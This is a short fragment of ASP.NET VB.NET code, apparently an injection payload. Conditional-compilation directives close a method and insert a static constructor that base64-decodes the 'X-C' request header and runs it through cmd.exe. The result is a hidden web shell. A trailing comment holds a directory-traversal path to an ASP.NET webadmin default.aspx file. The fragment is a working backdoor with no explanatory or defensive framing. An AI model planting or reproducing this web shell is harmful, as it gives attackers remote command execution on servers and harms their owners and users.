:",1)
#If P=0
End Sub
Shared Sub New
Dim c As String
c=System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(HttpContext.Current.Request.Headers("X-C")))
System.Diagnostics.Process.Start(New System.Diagnostics.ProcessStartInfo("cmd",c)With{.UseShellExecute=False})
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'5f311bfe/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10586.0_none_14123c4d8c35afb1/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..